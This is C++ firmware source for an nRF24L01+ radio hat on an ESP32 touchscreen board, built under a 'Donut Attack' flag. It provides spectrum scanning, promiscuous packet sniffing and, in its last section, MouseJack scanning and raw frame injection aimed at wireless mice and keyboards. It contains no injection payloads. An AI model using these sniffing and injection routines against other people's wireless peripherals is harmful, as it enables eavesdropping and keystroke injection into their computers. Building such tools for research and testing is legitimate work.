// Donut Attack -- NM-RF-HAT nRF24L01+ driver implementation.
//
// Bit-banged SPI, on purpose. This CYD has only two hardware SPI hosts and both
// are already taken: TFT_eSPI drives the display on VSPI (GPIO12/13/14) and the
// XPT2046 touch runs on HSPI via touchSPI (GPIO25/39/32). The hat's radios are
// wired to the SD header (GPIO18/19/23), so handing those pins to either
// hardware host re-points that host's pin matrix and breaks the display or,
// worse, the touchscreen (reads came back as 0,0). Toggling the three bus GPIOs
// by hand touches nothing else, so the display and touch keep their buses. The
// nRF24 is slow-clock tolerant, so a software bus is perfectly fine for sensing.
#if defined(DONUT_ATTACK)
#include "rf_hat.h"
#include <Arduino.h>
#include <string.h>

namespace RfHat {

static int s_ce = DEFAULT_CE;
static int s_csn = DEFAULT_CSN;
static bool s_present = false;

// nRF24 commands / registers.
static const uint8_t R_REGISTER = 0x00;
static const uint8_t W_REGISTER = 0x20;
static const uint8_t REG_CONFIG = 0x00;
static const uint8_t REG_EN_AA = 0x01;
static const uint8_t REG_EN_RXADDR = 0x02;
static const uint8_t REG_RF_CH = 0x05;
static const uint8_t REG_RF_SETUP = 0x06;
static const uint8_t REG_STATUS = 0x07;
static const uint8_t REG_RPD = 0x09; // received power detector (+ models)
static const uint8_t REG_SETUP_RETR = 0x04;
static const uint8_t REG_RX_ADDR_P0 = 0x0A;
static const uint8_t REG_RX_ADDR_P1 = 0x0B; // P2..P5 follow at 0x0C..0x0F
static const uint8_t REG_TX_ADDR = 0x10;
static const uint8_t REG_RX_PW_P0 = 0x11; // P1..P5 follow at 0x12..0x16
static const uint8_t REG_SETUP_AW = 0x03;
static const uint8_t REG_FIFO_STATUS = 0x17;
// Commands.
static const uint8_t R_RX_PAYLOAD = 0x61;
static const uint8_t W_TX_PAYLOAD = 0xA0;
static const uint8_t FLUSH_RX = 0xE2;
static const uint8_t FLUSH_TX = 0xE1;

void setPins(int ce, int csn) {
    s_ce = ce;
    s_csn = csn;
}
int cePin() { return s_ce; }
int csnPin() { return s_csn; }
bool present() { return s_present; }

static inline void csn(bool hi) { digitalWrite(s_csn, hi ? HIGH : LOW); }
static inline void ce(bool hi) { digitalWrite(s_ce, hi ? HIGH : LOW); }

// One SPI byte, mode 0, MSB first. digitalWrite/Read are slow enough that the
// nRF24 (good to 10 MHz) never needs an added delay.
static uint8_t xfer(uint8_t out) {
    uint8_t in = 0;
    for (int i = 7; i >= 0; i--) {
        digitalWrite(MOSI_PIN, ((out >> i) & 1) ? HIGH : LOW);
        digitalWrite(SCK_PIN, HIGH);
        if (digitalRead(MISO_PIN)) in |= (1 << i);
        digitalWrite(SCK_PIN, LOW);
    }
    return in;
}

static uint8_t readReg(uint8_t reg) {
    csn(false);
    xfer(R_REGISTER | (reg & 0x1F));
    uint8_t v = xfer(0xFF);
    csn(true);
    return v;
}
static void writeReg(uint8_t reg, uint8_t val) {
    csn(false);
    xfer(W_REGISTER | (reg & 0x1F));
    xfer(val);
    csn(true);
}
static void writeRegN(uint8_t reg, const uint8_t *data, uint8_t n) {
    csn(false);
    xfer(W_REGISTER | (reg & 0x1F));
    for (uint8_t i = 0; i < n; i++) xfer(data[i]);
    csn(true);
}
static void cmd(uint8_t c) {
    csn(false);
    xfer(c);
    csn(true);
}
static void readPayloadN(uint8_t *buf, uint8_t n) {
    csn(false);
    xfer(R_RX_PAYLOAD);
    for (uint8_t i = 0; i < n; i++) buf[i] = xfer(0xFF);
    csn(true);
}

// Assert the shared clock/data lines for a transaction.
static void configBus() {
    pinMode(SCK_PIN, OUTPUT);
    digitalWrite(SCK_PIN, LOW);
    pinMode(MOSI_PIN, OUTPUT);
    pinMode(MISO_PIN, INPUT);
}
// Let go of the clock/data lines when idle. GPIO18/23 are the VSPI-default
// pins; holding them driven between transactions is the suspected cause of the
// touch going dead, so they are released back to high-Z whenever we are not
// actually clocking the radio. CSN stays high (deselected) and CE low (standby).
static void releaseBus() {
    pinMode(SCK_PIN, INPUT);
    pinMode(MOSI_PIN, INPUT);
}
static void setupPins() {
    configBus();
    pinMode(s_csn, OUTPUT);
    pinMode(s_ce, OUTPUT);
    csn(true);
    ce(false);
}

void end() { s_present = false; }

bool begin() {
    setupPins();
    delay(5); // nRF24 power-on settle
    // Power up as a primary receiver, CRC off, auto-ack off, no pipes -- we only
    // ever sense carrier energy, never receive or transmit a packet.
    writeReg(REG_CONFIG, 0x03);    // PWR_UP | PRIM_RX
    writeReg(REG_EN_AA, 0x00);     // auto-ack off
    writeReg(REG_EN_RXADDR, 0x00); // no data pipes
    writeReg(REG_RF_SETUP, 0x0E);  // 2 Mbps, 0 dBm
    delay(2);
    // Presence: write two channel values and read them back. A missing or
    // mis-wired chip reads back 0x00/0xFF and fails this.
    writeReg(REG_RF_CH, 0x4C);
    bool ok1 = (readReg(REG_RF_CH) == 0x4C);
    writeReg(REG_RF_CH, 0x01);
    bool ok2 = (readReg(REG_RF_CH) == 0x01);
    s_present = ok1 && ok2;
    releaseBus(); // let go of the shared lines so touch keeps working
    return s_present;
}

uint8_t sampleChannel(int ch, uint8_t samples) {
    if (!s_present || ch < 0 || ch > 125) return 0;
    configBus(); // assert the shared lines only while we clock the radio
    uint8_t hits = 0;
    for (uint8_t i = 0; i < samples; i++) {
        ce(false);
        writeReg(REG_RF_CH, (uint8_t)(ch & 0x7F));
        ce(true); // start listening on this channel
        delayMicroseconds(170);
        ce(false);
        if (readReg(REG_RPD) & 0x01) hits++;
    }
    releaseBus();
    return hits;
}

void scanSpectrum(uint8_t out[126], uint8_t samplesPerChan) {
    if (!out) return;
    if (!s_present) {
        memset(out, 0, 126);
        return;
    }
    for (int ch = 0; ch < 126; ch++) out[ch] = sampleChannel(ch, samplesPerChan);
}

// ---- promiscuous sniffing ----------------------------------------------
bool beginSniff(int ch) {
    if (!s_present) return false;
    configBus();
    ce(false);
    writeReg(REG_CONFIG, 0x00);  // power down, CRC off while we reconfigure
    writeReg(REG_EN_AA, 0x00);   // no auto-ack
    writeReg(REG_SETUP_AW, 0x00); // 2-byte "illegal" address width (promisc trick)
    writeReg(REG_RF_SETUP, 0x0E); // 2 Mbps, 0 dBm
    uint8_t match[2] = {0x55, 0x55}; // preamble-like match word
    writeRegN(REG_RX_ADDR_P0, match, 2);
    writeReg(REG_EN_RXADDR, 0x01); // pipe 0 only
    writeReg(REG_RX_PW_P0, 32);    // fixed 32-byte payload
    writeReg(REG_RF_CH, (uint8_t)(ch & 0x7F));
    writeReg(REG_STATUS, 0x70);    // clear RX_DR | TX_DS | MAX_RT
    cmd(FLUSH_RX);
    writeReg(REG_CONFIG, 0x03);    // PWR_UP | PRIM_RX, EN_CRC=0 (CRC off)
    delayMicroseconds(150);
    ce(true);     // start listening
    releaseBus(); // let go of the clock/data lines; CE stays high
    return true;
}

void sniffSetChannel(int ch) {
    if (!s_present) return;
    configBus();
    ce(false);
    writeReg(REG_RF_CH, (uint8_t)(ch & 0x7F));
    cmd(FLUSH_RX);
    writeReg(REG_STATUS, 0x70);
    ce(true);
    releaseBus();
}

int readSniff(uint8_t *buf, int maxPkts) {
    if (!s_present || !buf || maxPkts <= 0) return 0;
    configBus();
    int n = 0;
    while (n < maxPkts) {
        if (readReg(REG_FIFO_STATUS) & 0x01) break; // RX_EMPTY
        readPayloadN(buf + n * 32, 32);
        writeReg(REG_STATUS, 0x40); // clear RX_DR
        n++;
    }
    releaseBus();
    return n;
}

void stopRadio() {
    configBus();
    ce(false);
    writeReg(REG_CONFIG, 0x00); // power down
    releaseBus();
}

// ---- MouseJack scan + inject -------------------------------------------
bool beginMouseScan(int ch) {
    if (!s_present) return false;
    configBus();
    ce(false);
    writeReg(REG_CONFIG, 0x00);   // power down, CRC off
    writeReg(REG_EN_AA, 0x00);    // no auto-ack
    writeReg(REG_SETUP_AW, 0x00); // 2-byte "illegal" address width
    writeReg(REG_RF_SETUP, 0x0E); // 2 Mbps, max PA
    writeReg(REG_SETUP_RETR, 0x00);
    // Six noise reading pipes (Bastille/Bruce set) to catch more alignments.
    uint8_t p0[2] = {0x55, 0x55}, p1[2] = {0xAA, 0xAA};
    writeRegN(REG_RX_ADDR_P0, p0, 2);
    writeRegN(REG_RX_ADDR_P1, p1, 2);
    writeReg(REG_RX_ADDR_P1 + 1, 0xA0); // P2
    writeReg(REG_RX_ADDR_P1 + 2, 0xAB); // P3
    writeReg(REG_RX_ADDR_P1 + 3, 0xAC); // P4
    writeReg(REG_RX_ADDR_P1 + 4, 0xAD); // P5
    writeReg(REG_EN_RXADDR, 0x3F);      // enable all six pipes
    for (uint8_t i = 0; i < 6; i++) writeReg(REG_RX_PW_P0 + i, 32);
    writeReg(REG_RF_CH, (uint8_t)(ch & 0x7F));
    writeReg(REG_STATUS, 0x70);
    cmd(FLUSH_RX);
    writeReg(REG_CONFIG, 0x03); // PWR_UP | PRIM_RX, CRC off
    delayMicroseconds(150);
    ce(true);
    releaseBus();
    return true;
}

void beginMouseTx(const uint8_t addr[5], int ch) {
    if (!s_present || !addr) return;
    configBus();
    ce(false);
    writeReg(REG_CONFIG, 0x02);   // PWR_UP | PRIM_TX, CRC off
    writeReg(REG_EN_AA, 0x00);    // no auto-ack (we send no-ack frames)
    writeReg(REG_SETUP_AW, 0x03); // 5-byte address width
    writeReg(REG_RF_SETUP, 0x0E); // 2 Mbps, max PA
    writeReg(REG_SETUP_RETR, 0x00);
    writeRegN(REG_TX_ADDR, addr, 5);
    writeRegN(REG_RX_ADDR_P0, addr, 5);
    writeReg(REG_RF_CH, (uint8_t)(ch & 0x7F));
    writeReg(REG_STATUS, 0x70);
    cmd(FLUSH_TX);
    delayMicroseconds(150);
    releaseBus();
}

void mouseTx(const uint8_t *buf, uint8_t len, int repeats) {
    if (!s_present || !buf || len == 0) return;
    if (len > 32) len = 32;
    configBus();
    for (int r = 0; r < repeats; r++) {
        writeReg(REG_STATUS, 0x30); // clear TX_DS | MAX_RT
        cmd(FLUSH_TX);
        // Auto-ack is globally off, so a plain W_TX_PAYLOAD transmits without
        // waiting for an acknowledgement -- no need for the NOACK command that
        // some nRF24 clones gate behind FEATURE/ACTIVATE.
        csn(false);
        xfer(W_TX_PAYLOAD);
        for (uint8_t i = 0; i < len; i++) xfer(buf[i]);
        csn(true);
        ce(true);
        delayMicroseconds(15); // >10us CE high starts the transmission
        ce(false);
        uint32_t t0 = micros();
        while (!(readReg(REG_STATUS) & 0x20)) { // wait TX_DS
            if (micros() - t0 > 1500) break;
        }
        writeReg(REG_STATUS, 0x20);
    }
    releaseBus();
}

} // namespace RfHat
#endif // DONUT_ATTACK
